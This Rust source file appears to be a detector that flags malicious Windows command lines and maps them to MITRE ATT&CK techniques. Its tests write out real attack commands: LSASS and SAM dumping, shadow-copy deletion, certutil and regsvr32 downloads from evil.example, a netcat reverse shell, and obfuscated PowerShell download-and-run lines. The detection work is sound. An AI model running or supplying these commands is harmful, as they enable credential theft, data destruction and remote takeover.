//! Command lines that attackers use on Windows, after the MITRE ATT&CK techniques and the public
//! rules of Sigma and Elastic

use crate::packets::dissect::apps::base64;
use crate::security::findings::Severity;

/// A command that has no good reason to run
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Verdict {
    pub severity: Severity,
    pub reason: &'static str,
    pub mitre: &'static str,
}

#[allow(clippy::unnecessary_wraps)] // every use returns it
fn v(severity: Severity, reason: &'static str, mitre: &'static str) -> Option<Verdict> {
    Some(Verdict {
        severity,
        reason,
        mitre,
    })
}

/// Undoes the tricks that hide a command from a reader: carets, quotes inside words, spacing
pub fn normalize(cmd: &str) -> String {
    let mut s: String = cmd
        .chars()
        .filter(|c| !matches!(c, '^' | '`' | '"' | '\''))
        .collect::<String>()
        .to_lowercase();
    while s.contains("  ") {
        s = s.replace("  ", " ");
    }
    s
}

/// Text of a PowerShell `-EncodedCommand`, which is base64 of UTF-16
pub fn encoded_command(cmd: &str) -> Option<String> {
    let words: Vec<&str> = cmd.split_whitespace().collect();
    let at = words.iter().position(|w| {
        let w = w.trim_start_matches(['-', '/']).to_lowercase();
        // PowerShell accepts any unambiguous start of the name
        !w.is_empty() && ("encodedcommand".starts_with(&w) || w == "ec")
    })?;
    if !words[at].starts_with(['-', '/']) {
        return None;
    }
    let raw = base64(words.get(at + 1)?.trim_matches(['"', '\'']));
    if raw.len() < 8 {
        return None;
    }
    let units: Vec<u16> = raw
        .as_chunks::<2>()
        .0
        .iter()
        .map(|c| u16::from_le_bytes(*c))
        .collect();
    let text = String::from_utf16_lossy(&units);
    let readable = text
        .chars()
        .filter(|c| c.is_ascii_graphic() || *c == ' ' || *c == '\n')
        .count();
    (readable * 10 > text.chars().count() * 8).then_some(text)
}

#[allow(clippy::too_many_lines)]
pub fn judge(cmd: &str) -> Option<Verdict> {
    use Severity::{Critical, High, Medium};
    let c = normalize(cmd);
    let has = |w: &str| c.contains(w);
    let all = |w: &[&str]| w.iter().all(|x| c.contains(x));
    let any = |w: &[&str]| w.iter().any(|x| c.contains(x));

    // stealing logins
    if all(&["comsvcs", "minidump"]) || (has("comsvcs.dll") && any(&["#24", "#+24", "#-"])) {
        return v(
            Critical,
            "dumps the memory that holds passwords (comsvcs MiniDump)",
            "T1003.001",
        );
    }
    if has("lsass") && any(&["procdump", "-ma ", "minidump", "dumpert", "out-minidump"]) {
        return v(
            Critical,
            "dumps the memory that holds passwords (LSASS)",
            "T1003.001",
        );
    }
    if any(&[
        "sekurlsa::",
        "lsadump::",
        "privilege::debug",
        "invoke-mimikatz",
        "kerberos::golden",
    ]) {
        return v(Critical, "runs the password stealer Mimikatz", "T1003.001");
    }
    if has("reg")
        && any(&[
            " save hklm\\sam",
            " save hklm\\security",
            " save hklm\\system",
            " export hklm\\sam",
        ])
    {
        return v(
            Critical,
            "copies the account database out of the registry",
            "T1003.002",
        );
    }
    if has("ntdsutil") && any(&["ifm", "ac i ntds"]) {
        return v(Critical, "copies the domain account database", "T1003.003");
    }
    // ransomware removes the way back first
    if all(&["vssadmin", "delete", "shadows"])
        || all(&["wmic", "shadowcopy", "delete"])
        || all(&["wbadmin", "delete"])
        || all(&["win32_shadowcopy", "delete"])
        || all(&["vssadmin", "resize", "shadowstorage"])
    {
        return v(
            Critical,
            "deletes the backups Windows keeps, as ransomware does",
            "T1490",
        );
    }
    if has("bcdedit") && any(&["recoveryenabled no", "ignoreallfailures"]) {
        return v(
            Critical,
            "turns off the repair of Windows, as ransomware does",
            "T1490",
        );
    }
    // blinding the defenders
    if any(&["set-mppreference", "add-mppreference"])
        && any(&[
            "disablerealtimemonitoring",
            "exclusionpath",
            "exclusionprocess",
            "exclusionextension",
            "disableioavprotection",
            "disablebehaviormonitoring",
        ])
        && !any(&["$false", " false", " 0"])
    {
        return v(High, "weakens Microsoft Defender", "T1562.001");
    }
    if any(&["amsiutils", "amsiinitfailed", "amsiscanbuffer"]) {
        return v(
            High,
            "switches off the script scanner of Windows (AMSI)",
            "T1562.001",
        );
    }
    if all(&["wevtutil", " cl "]) || has("clear-eventlog") {
        return v(High, "erases event logs", "T1070.001");
    }
    if has("netsh")
        && any(&[
            "advfirewall set allprofiles state off",
            "advfirewall set currentprofile state off",
            "firewall set opmode disable",
        ])
    {
        return v(High, "turns the firewall off", "T1562.004");
    }
    if any(&[
        "sc stop windefend",
        "sc config windefend",
        "net stop windefend",
        "sc delete windefend",
    ]) {
        return v(High, "stops Microsoft Defender", "T1562.001");
    }
    // Windows programs used to fetch and run code
    let web = any(&["http:", "https:", "ftp:", "\\\\"]);
    if has("mshta") && (web || any(&["javascript:", "vbscript:"])) {
        return v(
            High,
            "runs a script from the web through mshta",
            "T1218.005",
        );
    }
    if has("rundll32")
        && any(&[
            "javascript:",
            "vbscript:",
            "mshtml,runhtmlapplication",
            "http:",
            "https:",
        ])
    {
        return v(High, "runs a script through rundll32", "T1218.011");
    }
    if has("regsvr32") && (has("scrobj") || has("/i:http") || has("-i:http")) {
        return v(
            High,
            "runs a script from the web through regsvr32",
            "T1218.010",
        );
    }
    if has("certutil") && any(&["urlcache", "verifyctl", "-ping"]) && web {
        return v(High, "downloads a file with certutil", "T1105");
    }
    if has("certutil") && any(&["-decode", "/decode", "-decodehex", "/decodehex"]) {
        return v(High, "unpacks a hidden file with certutil", "T1140");
    }
    if has("bitsadmin") && has("/transfer") || has("start-bitstransfer") && web {
        return v(Medium, "downloads a file in the background (BITS)", "T1197");
    }
    if any(&[
        "msiexec",
        "installutil",
        "regasm",
        "regsvcs",
        "msbuild",
        "cmstp",
        "odbcconf",
    ]) && any(&["http:", "https:"])
        && !has("msiexec")
    {
        return v(
            High,
            "runs code from the web through a Windows tool",
            "T1218",
        );
    }
    if has("msiexec") && any(&["http:", "https:"]) && any(&["/q", "-q"]) {
        return v(
            High,
            "silently installs a package from the web",
            "T1218.007",
        );
    }
    if any(&[
        "stratum+tcp",
        "stratum+ssl",
        "--donate-level",
        "nicehash",
        "cryptonight",
        "randomx",
    ]) {
        return v(High, "mines cryptocurrency", "T1496");
    }
    if any(&["nc.exe", "ncat", "nc64"])
        && any(&[" -e ", " --exec", " -c "])
        && any(&["cmd", "powershell"])
    {
        return v(
            Critical,
            "gives a stranger a command prompt (reverse shell)",
            "T1059",
        );
    }
    if has("system.net.sockets.tcpclient") && any(&["getstream", "iex", "invoke-expression"]) {
        return v(
            Critical,
            "gives a stranger a command prompt (PowerShell reverse shell)",
            "T1059.001",
        );
    }
    if has("\\\\.\\pipe\\") && has("echo") && has("cmd") {
        return v(
            High,
            "raises its rights through a named pipe, as attack frameworks do",
            "T1134.001",
        );
    }
    let shell = any(&["powershell", "pwsh"]) || has("frombase64string");
    let fetch = any(&[
        "downloadstring",
        "downloadfile",
        "downloaddata",
        "invoke-webrequest",
        "invoke-restmethod",
        "iwr ",
        "irm ",
        "net.webclient",
        "curl ",
        "wget ",
    ]);
    let run = any(&[
        "iex",
        "invoke-expression",
        "start-process",
        "| powershell",
        "& {",
    ]);
    if fetch && run && (shell || has("iex")) {
        return v(High, "downloads and runs code in one step", "T1059.001");
    }
    if shell
        && has("frombase64string")
        && any(&[
            "iex",
            "invoke-expression",
            "assembly]::load",
            "gzipstream",
            "deflatestream",
        ])
    {
        return v(High, "unpacks and runs hidden code", "T1027");
    }
    if shell && has("virtualalloc") && any(&["createthread", "marshal"]) {
        return v(
            Critical,
            "places machine code into memory and runs it",
            "T1055",
        );
    }
    if any(&["powershell", "pwsh"]) {
        if let Some(inner) = encoded_command(cmd) {
            let inner = judge(&format!("powershell {inner}"));
            return inner.or_else(|| {
                // remote administration also encodes its commands, but has no reason to hide a window
                let hidden = any(&["-w hidden", "-windowstyle hidden", "-win hidden", "-w 1"]);
                v(
                    if hidden { High } else { Medium },
                    "runs an encoded PowerShell command",
                    "T1027",
                )
            });
        }
        if any(&["-w hidden", "-windowstyle hidden", "-win hidden"])
            && any(&["-ep bypass", "-exec bypass", "-executionpolicy bypass"])
            && any(&["http:", "https:", "\\temp\\", "\\appdata\\", "\\public\\"])
        {
            return v(
                High,
                "runs a hidden PowerShell script past the execution policy",
                "T1059.001",
            );
        }
    }
    if all(&["net", "user", "/add"]) && !has("/domain") {
        return v(Medium, "creates a user account", "T1136.001");
    }
    if all(&["net", "localgroup", "/add"]) && any(&["admin", "remote desktop"]) {
        return v(High, "gives an account administrator rights", "T1098");
    }
    if any(&["wmic", "invoke-wmimethod", "invoke-cimmethod"]) && all(&["process", "create"]) {
        return v(Medium, "starts a program through WMI", "T1047");
    }
    if any(&["fodhelper", "computerdefaults", "eventvwr"]) && has("reg add") {
        return v(High, "goes around the administrator prompt", "T1548.002");
    }
    None
}

#[cfg(test)]
#[allow(
    clippy::unwrap_used,
    clippy::similar_names,
    clippy::too_many_lines,
    clippy::assert_is_empty,
    clippy::many_single_char_names,
    clippy::items_after_statements
)]
mod tests {
    use super::*;

    fn tech(c: &str) -> Option<&'static str> {
        judge(c).map(|v| v.mitre)
    }

    #[test]
    fn test_attack_commands() {
        for (c, want) in [
            (
                r"rundll32.exe C:\windows\System32\comsvcs.dll, MiniDump 624 C:\t.dmp full",
                "T1003.001",
            ),
            (
                r"procdump64.exe -accepteula -ma lsass.exe out.dmp",
                "T1003.001",
            ),
            (r"reg save HKLM\SAM C:\sam.hiv", "T1003.002"),
            ("vssadmin.exe Delete Shadows /all /quiet", "T1490"),
            ("bcdedit /set {default} recoveryenabled No", "T1490"),
            ("wmic shadowcopy delete", "T1490"),
            (
                "powershell Set-MpPreference -DisableRealtimeMonitoring $true",
                "T1562.001",
            ),
            ("wevtutil cl Security", "T1070.001"),
            ("mshta.exe https://evil.example/a.hta", "T1218.005"),
            (
                r#"rundll32.exe javascript:"\..\mshtml,RunHTMLApplication ";"#,
                "T1218.011",
            ),
            (
                "regsvr32 /s /n /u /i:http://evil.example/x.sct scrobj.dll",
                "T1218.010",
            ),
            (
                "certutil -urlcache -split -f http://evil.example/a.exe a.exe",
                "T1105",
            ),
            (
                "xmrig.exe -o stratum+tcp://pool:3333 --donate-level 1",
                "T1496",
            ),
            ("nc.exe 10.0.0.1 4444 -e cmd.exe", "T1059"),
            (
                "powershell -c \"IEX(New-Object Net.WebClient).DownloadString('http://x/a')\"",
                "T1059.001",
            ),
            ("powershell iwr https://x/a.ps1 | iex", "T1059.001"),
            ("net localgroup administrators eve /add", "T1098"),
            // the same thing written to hide from a simple search
            (
                "p^o^w^e^r^s^h^e^l^l iw`r https://x/a.ps1 | i''ex",
                "T1059.001",
            ),
        ] {
            assert_eq!(tech(c), Some(want), "{c}");
        }
    }

    #[test]
    fn test_encoded_commands_are_read() {
        let enc = |s: &str| {
            let raw: Vec<u8> = s.encode_utf16().flat_map(u16::to_le_bytes).collect();
            const A: &[u8] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
            raw.chunks(3)
                .flat_map(|c| {
                    let n = u32::from(c[0]) << 16
                        | u32::from(*c.get(1).unwrap_or(&0)) << 8
                        | u32::from(*c.get(2).unwrap_or(&0));
                    (0..4).map(move |i| {
                        if i > c.len() {
                            '='
                        } else {
                            char::from(A[(n >> (18 - 6 * i) & 63) as usize])
                        }
                    })
                })
                .collect::<String>()
        };
        let bad = enc("vssadmin delete shadows /all");
        assert_eq!(
            encoded_command(&format!("powershell -enc {bad}")).unwrap(),
            "vssadmin delete shadows /all"
        );
        assert_eq!(
            tech(&format!("powershell.exe -nop -e {bad}")),
            Some("T1490")
        );
        let plain = enc("Get-ChildItem C:\\Users");
        let v = judge(&format!(
            "powershell -NoProfile -NonInteractive -EncodedCommand {plain}"
        ));
        assert_eq!(v.unwrap().severity, Severity::Medium);
        let v = judge(&format!("powershell -nop -w hidden -enc {plain}"));
        assert_eq!(v.unwrap().severity, Severity::High);
        let v = judge(&format!("powershell -EncodedCommand {plain}")).unwrap();
        assert_eq!((v.severity, v.mitre), (Severity::Medium, "T1027"));
    }

    #[test]
    fn test_everyday_commands_are_fine() {
        for c in [
            r"C:\Windows\System32\svchost.exe -k netsvcs -p -s Schedule",
            r"C:\Windows\system32\rundll32.exe C:\Windows\system32\shell32.dll,Control_RunDLL",
            r"powershell.exe -NoProfile -ExecutionPolicy Bypass -File C:\Tools\build.ps1",
            r"powershell -NoLogo",
            r"C:\Program Files\Git\bin\bash.exe -c curl https://example.com",
            r"msiexec.exe /i C:\Users\me\Downloads\app.msi",
            r"C:\Windows\System32\mshta.exe C:\Program Files\App\help.hta",
            r"certutil -hashfile a.iso SHA256",
            r"regsvr32 /s C:\Program Files\App\shell.dll",
            r"net user",
            r"powershell Set-MpPreference -DisableRealtimeMonitoring $false",
            r"cmd /c echo hello",
            r"node.exe C:\app\server.js",
            r"wevtutil qe System /c:1",
        ] {
            assert_eq!(judge(c), None, "{c}");
        }
    }
}
